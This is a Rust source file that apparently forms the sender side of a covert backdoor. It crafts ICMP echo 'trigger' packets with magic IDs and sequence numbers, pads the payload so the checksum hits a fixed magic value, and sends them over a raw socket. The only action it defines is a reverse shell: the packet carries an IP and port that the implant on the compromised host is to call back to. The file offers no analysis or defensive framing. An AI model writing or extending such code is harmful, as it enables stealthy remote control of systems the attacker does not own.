use std::net::Ipv4Addr;
use std::time::Duration;

use icmp_socket::{Icmpv4Message, RawSocket4};

use crate::config::{SEQ_MAGIC, TRIGGER_ICMP_CHECKSUM, TRIGGER_ICMP_ID, TRIGGER_ICMP_MAGIC};

#[repr(u8)]
#[derive(Copy, Clone, Debug, PartialEq, Eq)]
pub enum ActionKind {
    RevShell = 0x01,
}

impl ActionKind {
    pub const fn from_code(code: u8) -> Option<Self> {
        match code {
            0x01 => Some(Self::RevShell),
            _ => None,
        }
    }

    pub const fn code(self) -> u8 {
        self as u8
    }

    pub const fn from_seq(seq: u16) -> Option<Self> {
        if (seq & 0xff00) != SEQ_MAGIC {
            return None;
        }
        Self::from_code((seq & 0xff) as u8)
    }
}

pub fn sum_words(data: &[u8]) -> u64 {
    let mut sum = 0u64;
    let mut i = 0;
    while i + 1 < data.len() {
        sum += ((data[i] as u64) << 8) | (data[i + 1] as u64);
        i += 2;
    }
    if i < data.len() {
        sum += (data[i] as u64) << 8;
    }
    sum
}

pub fn fold(mut sum: u64) -> u16 {
    while sum >> 16 != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    sum as u16
}

pub fn icmp_checksum(msg: &[u8]) -> u16 {
    !fold(sum_words(msg))
}

pub fn patch_word(sum: u64, target: u16) -> u16 {
    let modulus = 0xffffu64;
    let s = fold(sum) as u64;
    let desired = u64::from(!target);
    ((desired + modulus - (s % modulus)) % modulus) as u16
}

fn header(seq: u16) -> [u8; 8] {
    let mut h = [8, 0, 0, 0, 0, 0, 0, 0];
    h[4..6].copy_from_slice(&TRIGGER_ICMP_ID.to_be_bytes());
    h[6..8].copy_from_slice(&seq.to_be_bytes());
    h
}

pub fn checksum_pad(seq: u16, payload: &[u8]) -> [u8; 2] {
    let h = header(seq);
    let mut msg = Vec::with_capacity(8 + payload.len());
    msg.extend_from_slice(&h);
    msg.extend_from_slice(payload);
    let w = patch_word(sum_words(&msg), TRIGGER_ICMP_CHECKSUM);
    if msg.len() % 2 == 0 {
        w.to_be_bytes()
    } else {
        w.to_le_bytes()
    }
}

pub fn wire_message(seq: u16, payload: &[u8]) -> Vec<u8> {
    let pad = checksum_pad(seq, payload);
    let mut data = payload.to_vec();
    data.extend_from_slice(&pad);
    let h = header(seq);
    let mut msg = Vec::with_capacity(8 + data.len());
    msg.extend_from_slice(&h);
    msg.extend_from_slice(&data);
    let c = icmp_checksum(&msg);
    msg[2..4].copy_from_slice(&c.to_be_bytes());
    msg
}

pub fn revshell_payload(ip: Ipv4Addr, port: u16) -> Vec<u8> {
    let mut data = ip.octets().to_vec();
    data.extend_from_slice(&port.to_be_bytes());
    data
}

pub fn send_trigger(dst: Ipv4Addr, action: ActionKind, payload: &[u8]) -> std::io::Result<()> {
    let seq = SEQ_MAGIC | action.code() as u16;
    let pad = checksum_pad(seq, payload);
    let mut data = payload.to_vec();
    data.extend_from_slice(&pad);

    let msg = Icmpv4Message::echo_request(TRIGGER_ICMP_ID, seq, data);
    let mut socket = RawSocket4::open()?;
    socket.set_read_timeout(Some(Duration::from_millis(500)))?;
    socket.send_to(dst, &msg)?;

    if let Ok((Icmpv4Message::EchoReply { identifier, sequence, .. }, from)) = socket.recv_from() {
        if identifier == TRIGGER_ICMP_ID && sequence == seq {
            println!("reply from {} id={:#x} seq={:#x}", from, identifier, sequence);
        }
    }
    Ok(())
}
